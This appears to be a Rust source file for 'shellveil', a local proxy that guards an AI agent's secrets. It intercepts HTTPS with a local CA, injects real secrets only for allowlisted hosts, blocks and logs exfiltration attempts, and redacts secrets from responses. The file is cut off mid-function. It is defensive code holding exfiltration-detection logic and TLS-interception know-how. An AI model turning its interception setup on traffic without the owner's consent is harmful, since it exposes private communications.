use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use anyhow::{anyhow, bail, Context, Result};
use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use rustls::pki_types::{CertificateDer, ServerName};
use rustls::{ClientConfig, RootCertStore};
use serde_json::json;
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{watch, Semaphore};
use tokio_rustls::{TlsAcceptor, TlsConnector};
use url::Url;

use crate::audit::{sanitize_terminal_text, AuditLog};
use crate::ca::LocalCa;
use crate::config::ProxyConfig;
use crate::vault::{normalize_host_only, random_hex_128, Vault};

const MAX_CONCURRENT_CONNS: usize = 64;
const MAX_HEADER_BYTES: usize = 64 * 1024;
const MAX_BODY_BYTES: usize = 16 * 1024 * 1024;
const CONNECT_TIMEOUT: Duration = Duration::from_secs(15);
const HEADER_READ_TIMEOUT: Duration = Duration::from_secs(30);

#[derive(Default)]
pub struct ProxyOptions {
    pub proxy_config: ProxyConfig,
    pub ca_dir: Option<PathBuf>,
    pub extra_upstream_roots: Vec<CertificateDer<'static>>,
}

pub struct ProxyServer {
    addr: SocketAddr,
    session_token: String,
    ca_cert_path: PathBuf,
    shutdown_tx: watch::Sender<bool>,
    runtime: Option<tokio::runtime::Runtime>,
}

struct ProxyState {
    vault: Arc<Vault>,
    audit: Arc<AuditLog>,
    ca: Arc<LocalCa>,
    proxy_cfg: ProxyConfig,
    expected_proxy_auth: String,
    tls_connector: TlsConnector,
}

impl ProxyServer {
    pub fn start(vault: Arc<Vault>, audit: Arc<AuditLog>, opts: ProxyOptions) -> Result<Self> {
        let ca = match &opts.ca_dir {
            Some(dir) => Arc::new(LocalCa::load_or_create(dir)?),
            None => Arc::new(LocalCa::load_or_create_default()?),
        };
        let ca_cert_path = ca.cert_path().to_path_buf();

        let mut root_store = RootCertStore::empty();
        root_store.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        for der in opts.extra_upstream_roots {
            let _ = root_store.add(der);
        }
        let client_cfg =
            ClientConfig::builder_with_provider(Arc::new(rustls::crypto::ring::default_provider()))
                .with_safe_default_protocol_versions()
                .context("failed to build upstream TLS versions")?
                .with_root_certificates(root_store)
                .with_no_client_auth();
        let tls_connector = TlsConnector::from(Arc::new(client_cfg));

        let session_token = random_hex_128();
        let expected_proxy_auth = format!(
            "Basic {}",
            STANDARD.encode(format!("shellveil:{}", session_token))
        );

        let runtime = tokio::runtime::Builder::new_multi_thread()
            .worker_threads(2)
            .enable_all()
            .build()
            .context("failed to build tokio runtime for shellveil proxy")?;

        let (shutdown_tx, mut shutdown_rx) = watch::channel(false);
        let listener = runtime.block_on(async { TcpListener::bind("127.0.0.1:0").await })?;
        let addr = listener.local_addr()?;

        let state = Arc::new(ProxyState {
            vault,
            audit,
            ca,
            proxy_cfg: opts.proxy_config,
            expected_proxy_auth,
            tls_connector,
        });

        let sem = Arc::new(Semaphore::new(MAX_CONCURRENT_CONNS));

        runtime.spawn(async move {
            loop {
                tokio::select! {
                    _ = shutdown_rx.changed() => {
                        if *shutdown_rx.borrow() {
                            break;
                        }
                    }
                    accepted = listener.accept() => {
                        match accepted {
                            Ok((stream, _)) => {
                                let Ok(permit) = Arc::clone(&sem).try_acquire_owned() else {
                                    let _ = write_simple_error(stream, 503, "Service Unavailable", "too many concurrent proxy connections").await;
                                    continue;
                                };
                                let st = Arc::clone(&state);
                                tokio::spawn(async move {
                                    let _permit = permit;
                                    let _ = handle_client_connection(stream, st).await;
                                });
                            }
                            Err(_) => break,
                        }
                    }
                }
            }
        });

        Ok(Self {
            addr,
            session_token,
            ca_cert_path,
            shutdown_tx,
            runtime: Some(runtime),
        })
    }

    pub fn addr(&self) -> SocketAddr {
        self.addr
    }

    pub fn url(&self) -> String {
        format!("http://shellveil:{}@{}", self.session_token, self.addr)
    }

    pub fn auth_header_value(&self) -> String {
        format!(
            "Basic {}",
            STANDARD.encode(format!("shellveil:{}", self.session_token))
        )
    }

    pub fn ca_cert_path(&self) -> &PathBuf {
        &self.ca_cert_path
    }
}

impl Drop for ProxyServer {
    fn drop(&mut self) {
        let _ = self.shutdown_tx.send(true);
        if let Some(rt) = self.runtime.take() {
            rt.shutdown_timeout(Duration::from_millis(250));
        }
    }
}

struct ParsedHttpMessage {
    first_line: String,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
}

async fn write_simple_error<S: AsyncWrite + Unpin>(
    mut stream: S,
    status: u16,
    reason: &str,
    msg: &str,
) -> Result<()> {
    let payload = json!({
        "blocked_by": "shellveil",
        "status": status,
        "error": msg,
    })
    .to_string();
    let resp = format!(
        "HTTP/1.1 {} {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        status,
        reason,
        payload.len(),
        payload
    );
    stream.write_all(resp.as_bytes()).await?;
    stream.flush().await?;
    Ok(())
}

async fn write_proxy_auth_required<S: AsyncWrite + Unpin>(stream: &mut S) -> Result<()> {
    let payload = json!({
        "blocked_by": "shellveil",
        "error": "missing or invalid Proxy-Authorization token"
    })
    .to_string();
    let resp = format!(
        "HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: Basic realm=\"shellveil\"\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        payload.len(),
        payload
    );
    stream.write_all(resp.as_bytes()).await?;
    stream.flush().await?;
    Ok(())
}

async fn write_exfil_403<S: AsyncWrite + Unpin>(
    stream: &mut S,
    secret_key: &str,
    host: &str,
) -> Result<()> {
    let payload = json!({
        "blocked_by": "shellveil",
        "reason": "secret exfiltration attempt",
        "secret": secret_key,
        "host": host,
    })
    .to_string();
    let resp = format!(
        "HTTP/1.1 403 Forbidden\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        payload.len(),
        payload
    );
    stream.write_all(resp.as_bytes()).await?;
    stream.flush().await?;
    Ok(())
}

async fn handle_client_connection(mut client: TcpStream, state: Arc<ProxyState>) -> Result<()> {
    let Some(req) = read_http_request(&mut client, HEADER_READ_TIMEOUT).await? else {
        return Ok(());
    };

    // Enforce per-session Proxy-Authorization token on all proxy connections.
    if !verify_proxy_auth(&req.headers, &state.expected_proxy_auth) {
        let _ = write_proxy_auth_required(&mut client).await;
        return Ok(());
    }

    let mut parts = req.first_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let target = parts.next().unwrap_or("");
    let version = parts.next().unwrap_or("HTTP/1.1");

    if method.eq_ignore_ascii_case("CONNECT") {
        handle_connect(client, target, state).await
    } else {
        handle_plain_http(
            client,
            method,
            target,
            version,
            req.headers,
            req.body,
            state,
        )
        .await
    }
}

fn verify_proxy_auth(headers: &[(String, String)], expected: &str) -> bool {
    headers.iter().any(|(k, v)| {
        k.eq_ignore_ascii_case("proxy-authorization") && constant_time_eq(v.trim(), expected)
    })
}

fn constant_time_eq(a: &str, b: &str) -> bool {
    let ab = a.as_bytes();
    let bb = b.as_bytes();
    if ab.len() != bb.len() {
        return false;
    }
    let mut diff = 0u8;
    for (&x, &y) in ab.iter().zip(bb.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn should_mitm_host(state: &ProxyState, host_only: &str) -> bool {
    if Vault::host_allowed(&state.proxy_cfg.bypass_hosts, host_only) {
        return false;
    }
    state.proxy_cfg.mitm_all
        || state.vault.is_any_secret_host(host_only)
        || Vault::host_allowed(&state.proxy_cfg.inspect_hosts, host_only)
}

async fn handle_connect(mut client: TcpStream, target: &str, state: Arc<ProxyState>) -> Result<()> {
    let Ok((host_only, port, connect_addr)) = parse_connect_authority(target) else {
        let _ = write_simple_error(client, 400, "Bad Request", "invalid CONNECT authority").await;
        return Ok(());
    };

    if should_mitm_host(&state, &host_only) {
        // Selective HTTPS MITM: terminate TLS with our local CA, inspect & swap secrets, forward over TLS.
        let server_cfg = match state.ca.server_config_for_host(&host_only) {
            Ok(cfg) => cfg,
            Err(err) => {
                let _ = write_simple_error(
                    client,
                    502,
                    "Bad Gateway",
                    &format!("failed to mint MITM cert: {}", err),
                )
                .await;
                return Ok(());
            }
        };

        client
            .write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")
            .await?;
        client.flush().await?;

        let acceptor = TlsAcceptor::from(server_cfg);
        let mut tls_client =
            match tokio::time::timeout(CONNECT_TIMEOUT, acceptor.accept(client)).await {
                Ok(Ok(s)) => s,
                _ => return Ok(()),
            };

        handle_mitm_https_session(&mut tls_client, &host_only, port, &connect_addr, state).await
    } else {
        // Raw CONNECT tunnel with connect timeout and NO 10s idle timeout.
        let upstream =
            match tokio::time::timeout(CONNECT_TIMEOUT, TcpStream::connect(&connect_addr)).await {
                Ok(Ok(s)) => s,
                Ok(Err(err)) => {
                    let _ = write_simple_error(
                        client,
                        502,
                        "Bad Gateway",
                        &format!("upstream connect failed: {}", err),
                    )
                    .await;
                    return Ok(());
                }
                Err(_) => {
                    let _ = write_simple_error(
                        client,
                        504,
                        "Gateway Timeout",
                        "upstream connect timed out",
                    )
                    .await;
                    return Ok(());
                }
            };

        client
            .write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")
            .await?;
        client.flush().await?;

        let mut upstream = upstream;
        let _ = tokio::io::copy_bidirectional(&mut client, &mut upstream).await;
        Ok(())
    }
}

async fn handle_mitm_https_session<S: AsyncRead + AsyncWrite + Unpin>(
    client: &mut S,
    tunnel_host: &str,
    tunnel_port: u16,
    connect_addr: &str,
    state: Arc<ProxyState>,
) -> Result<()> {
    let Some(req) = read_http_request(client, HEADER_READ_TIMEOUT).await? else {
        return Ok(());
    };

    let mut parts = req.first_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let raw_target = parts.next().unwrap_or("/");
    let version = parts.next().unwrap_or("HTTP/1.1");

    if raw_target.contains('@') && !raw_target.starts_with('/') {
        let _ = write_simple_error(client, 400, "Bad Request", "userinfo not allowed in URI").await;
        return Ok(());
    }

    let origin_path = if raw_target.starts_with('/') {
        raw_target.to_string()
    } else if let Ok(url) = Url::parse(raw_target) {
        let mut p = url.path().to_string();
        if let Some(q) = url.query() {
            p.push('?');
            p.push_str(q);
        }
        p
    } else {
        let _ =
            write_simple_error(client, 400, "Bad Request", "invalid HTTPS request target").await;
        return Ok(());
    };

    // Validate Host header(s) against tunnel authority (prevent Host desync).
    if let Err(msg) = validate_host_headers(&req.headers, tunnel_host) {
        let _ = write_simple_error(client, 400, "Bad Request", &msg).await;
        return Ok(());
    }

    let host_header = format_host_header(tunnel_host, tunnel_port, 443);

    let transformed = match scan_and_transform_request(
        &state.vault,
        &state.audit,
        tunnel_host,
        &origin_path,
        req.headers,
        req.body,
        &host_header,
    ) {
        TransformOutcome::Allowed(t) => t,
        TransformOutcome::BlockedExfil { secret_key } => {
            let _ = write_exfil_403(client, &secret_key, tunnel_host).await;
            return Ok(());
        }
        TransformOutcome::BadRequest(msg) => {
            let _ = write_simple_error(client, 400, "Bad Request", &msg).await;
            return Ok(());
        }
    };

    // Connect upstream over TLS.
    let tcp = match tokio::time::timeout(CONNECT_TIMEOUT, TcpStream::connect(connect_addr)).await {
        Ok(Ok(s)) => s,
        Ok(Err(err)) => {
            let _ = write_simple_error(
                client,
                502,
                "Bad Gateway",
                &format!("upstream connect failed: {}", err),
            )
            .await;
            return Ok(());
        }
        Err(_) => {
            let _ =
                write_simple_error(client, 504, "Gateway Timeout", "upstream connect timed out")
                    .await;
            return Ok(());
        }
    };

    let server_name = match ServerName::try_from(tunnel_host.to_string()) {
        Ok(sn) => sn,
        Err(_) => {
            let _ = write_simple_error(client, 400, "Bad Request", "invalid TLS server name").await;
            return Ok(());
        }
    };

    let mut tls_upstream = match tokio::time::timeout(
        CONNECT_TIMEOUT,
        state.tls_connector.connect(server_name, tcp),
    )
    .await
    {
        Ok(Ok(s)) => s,
        Ok(Err(err)) => {
            let _ = write_simple_error(
                client,
                502,
                "Bad Gateway",
                &format!("upstream TLS handshake failed: {}", err),
            )
            .await;
            return Ok(());
        }
        Err(_) => {
            let _ = write_simple_error(
                client,
                504,
                "Gateway Timeout",
                "upstream TLS handshake timed out",
            )
            .await;
            return Ok(());
        }
    };

    forward_and_redact(
        client,
        &mut tls_upstream,
        method,
        version,
        transformed,
        &state.vault,
        &state.audit,
        tunnel_host,
    )
    .await
}

async fn handle_plain_http(
    mut client: TcpStream,
    method: &str,
    target: &str,
    version: &str,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
    state: Arc<ProxyState>,
) -> Result<()> {
    let Ok(parsed_target) = parse_http_proxy_target(target) else {
        let _ = write_simple_error(
            client,
            400,
            "Bad Request",
            "invalid proxy request URI (absolute http:// URI without userinfo required)",
        )
        .await;
        return Ok(());
    };

    // Reject duplicate or conflicting Host headers.
    if let Err(msg) = validate_host_headers(&headers, &parsed_target.host_only) {
        let _ = write_simple_error(client, 400, "Bad Request", &msg).await;
        return Ok(());
    }

    let host_header = format_host_header(&parsed_target.host_only, parsed_target.port, 80);

    let transformed = match scan_and_transform_request(
        &state.vault,
        &state.audit,
        &parsed_target.host_only,
        &parsed_target.origin_path,
        headers,
        body,
        &host_header,
    ) {
        TransformOutcome::Allowed(t) => t,
        TransformOutcome::BlockedExfil { secret_key } => {
            let _ = write_exfil_403(&mut client, &secret_key, &parsed_target.host_only).await;
            return Ok(());
        }
        TransformOutcome::BadRequest(msg) => {
            let _ = write_simple_error(client, 400, "Bad Request", &msg).await;
            return Ok(());
        }
    };

    let mut upstream = match tokio::time::timeout(
        CONNECT_TIMEOUT,
        TcpStream::connect(&parsed_target.connect_addr),
    )
    .await
    {
        Ok(Ok(s)) => s,
        Ok(Err(err)) => {
            let _ = write_simple_error(
                client,
                502,
                "Bad Gateway",
                &format!("upstream connect failed: {}", err),
            )
            .await;
            return Ok(());
        }
        Err(_) => {
            let _ =
                write_simple_error(client, 504, "Gateway Timeout", "upstream connect timed out")
                    .await;
            return Ok(());
        }
    };

    forward_and_redact(
        &mut client,
        &mut upstream,
        method,
        version,
        transformed,
        &state.vault,
        &state.audit,
        &parsed_target.host_only,
    )
    .await
}

struct ParsedHttpTarget {
    host_only: String,
    port: u16,
    connect_addr: String,
    origin_path: String,
}

/// Strictly parse an HTTP proxy target URI (case-insensitive scheme, rejects `@` userinfo,
/// properly handles IPv6 `[addr]:port`).
fn parse_http_proxy_target(target: &str) -> Result<ParsedHttpTarget> {
    // Reject `@` anywhere in the authority portion before path/query
    let authority_slice = target
        .split_once("://")
        .map(|(_, rest)| rest.split(['/', '?', '#']).next().unwrap_or(rest))
        .unwrap_or("");
    if authority_slice.contains('@') {
        bail!("userinfo `@` is forbidden in proxy target");
    }

    let url = Url::parse(target).context("invalid absolute proxy URI")?;
    let scheme = url.scheme();
    if !scheme.eq_ignore_ascii_case("http") {
        bail!("unsupported proxy URI scheme `{}`", scheme);
    }
    if !url.username().is_empty() || url.password().is_some() {
        bail!("userinfo is forbidden in proxy target");
    }
    let raw_host = url
        .host_str()
        .ok_or_else(|| anyhow!("missing host in proxy URI"))?;
    let host_only =
        normalize_host_only(raw_host).ok_or_else(|| anyhow!("invalid host in proxy URI"))?;
    let port = url.port_or_known_default().unwrap_or(80);
    let connect_addr = if host_only.contains(':') {
        format!("[{}]:{}", host_only, port)
    } else {
        format!("{}:{}", host_only, port)
    };

    let mut origin_path = url.path().to_string();
    if origin_path.is_empty() {
        origin_path.push('/');
    }
    if let Some(q) = url.query() {
        origin_path.push('?');
        origin_path.push_str(q);
    }

    Ok(ParsedHttpTarget {
        host_only,
        port,
        connect_addr,
        origin_path,
    })
}

/// Strictly parse a `CONNECT` authority (`host:port` or `[ipv6]:port`).
fn parse_connect_authority(target: &str) -> Result<(String, u16, String)> {
    let trimmed = target.trim();
    if trimmed.is_empty() || trimmed.contains('@') || trimmed.contains('/') {
        bail!("invalid CONNECT authority");
    }

    if let Some(rest) = trimmed.strip_prefix('[') {
        let end = rest
            .find(']')
            .ok_or_else(|| anyhow!("unclosed IPv6 bracket"))?;
        let ipv6 = &rest[..end];
        let after = &rest[end + 1..];
        let port: u16 = if let Some(p) = after.strip_prefix(':') {
            p.parse().context("invalid IPv6 port")?
        } else if after.is_empty() {
            443
        } else {
            bail!("invalid trailing bytes after IPv6 literal");
        };
        let host_only = normalize_host_only(ipv6).ok_or_else(|| anyhow!("invalid IPv6 address"))?;
        let connect_addr = format!("[{}]:{}", host_only, port);
        return Ok((host_only, port, connect_addr));
    }

    let (host_part, port) = if let Some((h, p)) = trimmed.rsplit_once(':') {
        let port: u16 = p.parse().context("invalid port")?;
        (h, port)
    } else {
        (trimmed, 443)
    };

    let host_only =
        normalize_host_only(host_part).ok_or_else(|| anyhow!("invalid CONNECT host"))?;
    let connect_addr = format!("{}:{}", host_only, port);
    Ok((host_only, port, connect_addr))
}

/// Reject duplicate `Host:` headers or any `Host:` header whose normalized host conflicts
/// with `expected_host`.
fn validate_host_headers(headers: &[(String, String)], expected_host: &str) -> Result<(), String> {
    let host_headers: Vec<&str> = headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case("host"))
        .map(|(_, v)| v.trim())
        .collect();

    if host_headers.len() > 1 {
        return Err("duplicate Host headers rejected".into());
    }
    if let Some(&h) = host_headers.first() {
        let Some(norm) = normalize_host_only(h) else {
            return Err("malformed Host header rejected".into());
        };
        if norm != expected_host {
            return Err(format!(
                "Host header `{}` conflicts with request target `{}`",
                sanitize_terminal_text(h),
                sanitize_terminal_text(expected_host)
            ));
        }
    }
    Ok(())
}

fn format_host_header(host_only: &str, port: u16, default_port: u16) -> String {
    let bracketed = if host_only.contains(':') {
        format!("[{}]", host_only)
    } else {
        host_only.to_string()
    };
    if port == default_port {
        bracketed
    } else {
        format!("{}:{}", bracketed, port)
    }
}

struct TransformedRequest {
    origin_path: String,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
    injected_keys: Vec<String>,
}

enum TransformOutcome {
    Allowed(TransformedRequest),
    BlockedExfil { secret_key: String },
    BadRequest(String),
}

fn scan_and_transform_request(
    vault: &Vault,
    audit: &AuditLog,
    host_only: &str,
    origin_path: &str,
    headers: Vec<(String, String)>,
    mut body: Vec<u8>,
    normalized_host_header: &str,
) -> TransformOutcome {
    let mut new_path = origin_path.to_string();
    let mut new_headers: Vec<(String, String)> = headers
        .into_iter()
        .filter(|(k, _)| {
            !k.eq_ignore_ascii_case("proxy-connection")
                && !k.eq_ignore_ascii_case("proxy-authorization")
                && !k.eq_ignore_ascii_case("transfer-encoding")
                && !k.eq_ignore_ascii_case("host")
                && !k.eq_ignore_ascii_case("connection")
                && !k.eq_ignore_ascii_case("content-length")
        })
        .collect();

    // Decode any HTTP Basic Auth headers so we can inspect them for raw/placeholder secrets.
    let decoded_basic_auths: Vec<Vec<u8>> = new_headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case("authorization"))
        .filter_map(|(_, v)| {
            let trimmed = v.trim();
            let rest = trimmed
                .strip_prefix("Basic ")
                .or_else(|| trimmed.strip_prefix("basic "))?;
            STANDARD.decode(rest.trim()).ok()
        })
        .collect();

    let mut injected_keys = Vec::new();

    for entry in vault.entries() {
        let placeholder_found_uri = contains_placeholder_str(&new_path, entry);
        let placeholder_found_hdr = new_headers
            .iter()
            .any(|(k, v)| contains_placeholder_str(k, entry) || contains_placeholder_str(v, entry))
            || decoded_basic_auths
                .iter()
                .any(|d| contains_subslice(d, entry.placeholder.as_bytes()));
        let placeholder_found_body = contains_placeholder_bytes(&body, entry);

        let real_found_uri = contains_real_str(&new_path, entry);
        let real_found_hdr = new_headers
            .iter()
            .any(|(k, v)| contains_real_str(k, entry) || contains_real_str(v, entry))
            || decoded_basic_auths
                .iter()
                .any(|d| contains_subslice(d, entry.real_value.as_bytes()));
        let real_found_body = contains_real_bytes(&body, entry);

        let any_placeholder =
            placeholder_found_uri || placeholder_found_hdr || placeholder_found_body;
        let any_real = real_found_uri || real_found_hdr || real_found_body;

        if any_placeholder || any_real {
            if !Vault::host_allowed(&entry.allowed_hosts, host_only) {
                let kind_label = if any_real {
                    "real secret"
                } else {
                    "secret placeholder"
                };
                audit.record(
                    "BLOCKED_EXFIL",
                    "DENY",
                    Some(host_only.to_string()),
                    Some(entry.key.clone()),
                    format!("blocked {} exfiltration to {}", kind_label, host_only),
                );
                eprintln!(
                    "\x1b[1;41;97m SHELLVEIL BLOCKED EXFIL \x1b[0m secret=\x1b[1m{}\x1b[0m host=\x1b[31m{}\x1b[0m (not in allowlist)",
                    sanitize_terminal_text(&entry.key),
                    sanitize_terminal_text(host_only)
                );
                return TransformOutcome::BlockedExfil {
                    secret_key: entry.key.clone(),
                };
            }

            // Host IS allowlisted -> inject real secret for any placeholder occurrences.
            if any_placeholder {
                if (placeholder_found_uri || placeholder_found_hdr)
                    && (entry.real_value.contains('\r') || entry.real_value.contains('\n'))
                {
                    return TransformOutcome::BadRequest(format!(
                        "refusing to inject secret `{}` containing CR/LF into HTTP headers/URI",
                        entry.key
                    ));
                }

                new_path = new_path.replace(&entry.placeholder, &entry.real_value);
                for (_, v) in &mut new_headers {
                    *v = v.replace(&entry.placeholder, &entry.real_value);
                }
                body = replace_bytes(
                    &body,
                    entry.placeholder.as_bytes(),
                    entry.real_value.as_bytes(),
                );
                injected_keys.push(entry.key.clone());
            }
        }
    }

    // Always normalize/overwrite Host header to validated authority.
    new_headers.insert(0, ("Host".to_string(), normalized_host_header.to_string()));
    if !body.is_empty() {
        new_headers.push(("Content-Length".to_string(), body.len().to_string()));
    }
    new_headers.push(("Connection".to_string(), "close".to_string()));

    TransformOutcome::Allowed(TransformedRequest {
        origin_path: new_path,
        headers: new_headers,
        body,
        injected_keys,
    })
}

fn contains_placeholder_str(haystack: &str, e: &crate::vault::SecretEntry) -> bool {
    haystack.contains(&e.placeholder)
        || haystack.contains(&e.placeholder_b64)
        || haystack.contains(&e.placeholder_b64_url)
        || (e.placeholder_url != e.placeholder && haystack.contains(&e.placeholder_url))
        || contains_ascii_case_insensitive(haystack.as_bytes(), e.placeholder_hex.as_bytes())
}

fn contains_placeholder_bytes(haystack: &[u8], e: &crate::vault::SecretEntry) -> bool {
    contains_subslice(haystack, e.placeholder.as_bytes())
        || contains_subslice(haystack, e.placeholder_b64.as_bytes())
        || contains_subslice(haystack, e.placeholder_b64_url.as_bytes())
        || (e.placeholder_url != e.placeholder
            && contains_subslice(haystack, e.placeholder_url.as_bytes()))
        || contains_ascii_case_insensitive(haystack, e.placeholder_hex.as_bytes())
}

fn contains_real_str(haystack: &str, e: &crate::vault::SecretEntry) -> bool {
    if e.real_value.len() < 6 {
        return false;
    }
    haystack.contains(e.real_value.as_str())
        || haystack.contains(e.real_b64.as_str())
        || haystack.contains(e.real_b64_url.as_str())
        || (e.real_url.as_str() != e.real_value.as_str() && haystack.contains(e.real_url.as_str()))
        || contains_ascii_case_insensitive(haystack.as_bytes(), e.real_hex.as_bytes())
}

fn contains_real_bytes(haystack: &[u8], e: &crate::vault::SecretEntry) -> bool {
    if e.real_value.len() < 6 {
        return false;
    }
    contains_subslice(haystack, e.real_value.as_bytes())
        || contains_subslice(haystack, e.real_b64.as_bytes())
        || contains_subslice(haystack, e.real_b64_url.as_bytes())
        || (e.real_url.as_str() != e.real_value.as_str()
            && contains_subslice(haystack, e.real_url.as_bytes()))
        || contains_ascii_case_insensitive(haystack, e.real_hex.as_bytes())
}

fn contains_subslice(haystack: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && haystack.windows(needle.len()).any(|w| w == needle)
}

fn contains_ascii_case_insensitive(haystack: &[u8], lower_needle: &[u8]) -> bool {
    if lower_needle.is_empty() || haystack.len() < lower_needle.len() {
        return false;
    }
    haystack.windows(lower_needle.len()).any(|w| {
        w.iter()
            .zip(lower_needle.iter())
            .all(|(&a, &b)| a.to_ascii_lowercase() == b)
    })
}

fn replace_bytes(haystack: &[u8], needle: &[u8], replacement: &[u8]) -> Vec<u8> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return haystack.to_vec();
    }
    let mut out = Vec::with_capacity(haystack.len());
    let mut i = 0;
    while i < haystack.len() {
        if i + needle.len() <= haystack.len() && &haystack[i..i + needle.len()] == needle {
            out.extend_from_slice(replacement);
            i += needle.len();
        } else {
            out.push(haystack[i]);
            i += 1;
        }
    }
    out
}

#[allow(clippy::too_many_arguments)]
async fn forward_and_redact<C, U>(
    client: &mut C,
    upstream: &mut U,
    method: &str,
    version: &str,
    req: TransformedRequest,
    vault: &Vault,
    audit: &AuditLog,
    host_only: &str,
) -> Result<()>
where
    C: AsyncWrite + Unpin,
    U: AsyncRead + AsyncWrite + Unpin,
{
    let mut head = format!("{} {} {}\r\n", method, req.origin_path, version);
    for (k, v) in &req.headers {
        head.push_str(k);
        head.push_str(": ");
        head.push_str(v);
        head.push_str("\r\n");
    }
    head.push_str("\r\n");

    upstream.write_all(head.as_bytes()).await?;
    if !req.body.is_empty() {
        upstream.write_all(&req.body).await?;
    }
    upstream.flush().await?;

    for key in req.injected_keys {
        audit.record(
            "INJECTED_SECRET",
            "ALLOW",
            Some(host_only.to_string()),
            Some(key.clone()),
            format!("injected {} in-flight to allowlisted {}", key, host_only),
        );
    }

    // Read upstream response headers (with header timeout), then stream or redact body with NO idle timeout.
    let Some((status_line, resp_headers, initial_body)) =
        read_http_head(upstream, HEADER_READ_TIMEOUT).await?
    else {
        return Ok(());
    };

    let is_chunked = resp_headers.iter().any(|(k, v)| {
        k.eq_ignore_ascii_case("transfer-encoding") && v.to_ascii_lowercase().contains("chunked")
    });
    let content_length: Option<usize> = resp_headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("content-length"))
        .and_then(|(_, v)| v.trim().parse().ok());
    let is_sse = resp_headers.iter().any(|(k, v)| {
        k.eq_ignore_ascii_case("content-type")
            && v.to_ascii_lowercase().contains("text/event-stream")
    });

    // Redact response headers too.
    let mut clean_headers = Vec::with_capacity(resp_headers.len());
    let mut total_redactions = 0usize;
    for (k, v) in resp_headers {
        let (clean_v, n) = vault.redact_text(&v);
        total_redactions += n;
        clean_headers.push((k, clean_v));
    }

    if let Some(cl) = content_length {
        if !is_chunked && !is_sse && cl <= MAX_BODY_BYTES {
            let mut body = initial_body;
            while body.len() < cl {
                let mut tmp = vec![0u8; (cl - body.len()).min(16384)];
                let n = upstream.read(&mut tmp).await?;
                if n == 0 {
                    break;
                }
                body.extend_from_slice(&tmp[..n]);
            }
            let (clean_body, n) = vault.redact_bytes(&body);
            total_redactions += n;
            if total_redactions > 0 {
                audit.record(
                    "REDACTED_RESP",
                    "REDACT",
                    Some(host_only.to_string()),
                    None,
                    format!(
                        "redacted {} secret occurrence(s) in HTTP response",
                        total_redactions
                    ),
                );
            }

            let mut resp_head = format!("{}\r\n", status_line);
            for (k, v) in clean_headers {
                if k.eq_ignore_ascii_case("content-length") {
                    resp_head.push_str(&format!("Content-Length: {}\r\n", clean_body.len()));
                } else {
                    resp_head.push_str(&format!("{}: {}\r\n", k, v));
                }
            }
            resp_head.push_str("\r\n");
            client.write_all(resp_head.as_bytes()).await?;
            client.write_all(&clean_body).await?;
            client.flush().await?;
            return Ok(());
        }
    }

    // Streaming path (chunked, SSE, or unknown length): NO idle timeout!
    let mut resp_head = format!("{}\r\n", status_line);
    for (k, v) in clean_headers {
        if is_chunked && k.eq_ignore_ascii_case("content-length") {
            continue;
        }
        resp_head.push_str(&format!("{}: {}\r\n", k, v));
    }
    resp_head.push_str("\r\n");
    client.write_all(resp_head.as_bytes()).await?;
    client.flush().await?;

    let mut redactor = vault.streaming_redactor();

    if is_chunked {
        let mut raw_buf = initial_body;
        let mut done = false;
        while !done {
            while let Some((chunk_data, consumed, is_last)) = try_decode_one_chunk(&raw_buf) {
                raw_buf.drain(..consumed);
                if is_last {
                    let (tail, n) = redactor.flush();
                    total_redactions += n;
                    if !tail.is_empty() {
                        write_chunk(client, &tail).await?;
                    }
                    client.write_all(b"0\r\n\r\n").await?;
                    client.flush().await?;
                    done = true;
                    break;
                }
                let (emit, n) = redactor.push(&chunk_data);
                total_redactions += n;
                if !emit.is_empty() {
                    write_chunk(client, &emit).await?;
                    client.flush().await?;
                }
            }
            if done {
                break;
            }
            let mut tmp = [0u8; 8192];
            let n = upstream.read(&mut tmp).await?;
            if n == 0 {
                let (tail, rn) = redactor.flush();
                total_redactions += rn;
                if !tail.is_empty() {
                    write_chunk(client, &tail).await?;
                }
                client.write_all(b"0\r\n\r\n").await?;
                client.flush().await?;
                break;
            }
            raw_buf.extend_from_slice(&tmp[..n]);
        }
    } else {
        if !initial_body.is_empty() {
            let (emit, n) = redactor.push(&initial_body);
            total_redactions += n;
            if !emit.is_empty() {
                client.write_all(&emit).await?;
                client.flush().await?;
            }
        }
        let mut tmp = [0u8; 8192];
        loop {
            let n = upstream.read(&mut tmp).await?;
            if n == 0 {
                break;
            }
            let (emit, rn) = redactor.push(&tmp[..n]);
            total_redactions += rn;
            if !emit.is_empty() {
                client.write_all(&emit).await?;
                client.flush().await?;
            }
        }
        let (tail, rn) = redactor.flush();
        total_redactions += rn;
        if !tail.is_empty() {
            client.write_all(&tail).await?;
            client.flush().await?;
        }
    }

    if total_redactions > 0 {
        audit.record(
            "REDACTED_RESP",
            "REDACT",
            Some(host_only.to_string()),
            None,
            format!(
                "redacted {} secret occurrence(s) in streaming HTTP response",
                total_redactions
            ),
        );
    }

    Ok(())
}

async fn write_chunk<W: AsyncWrite + Unpin>(w: &mut W, data: &[u8]) -> Result<()> {
    let header = format!("{:x}\r\n", data.len());
    w.write_all(header.as_bytes()).await?;
    w.write_all(data).await?;
    w.write_all(b"\r\n").await?;
    Ok(())
}

async fn read_http_head<R: AsyncRead + Unpin>(
    stream: &mut R,
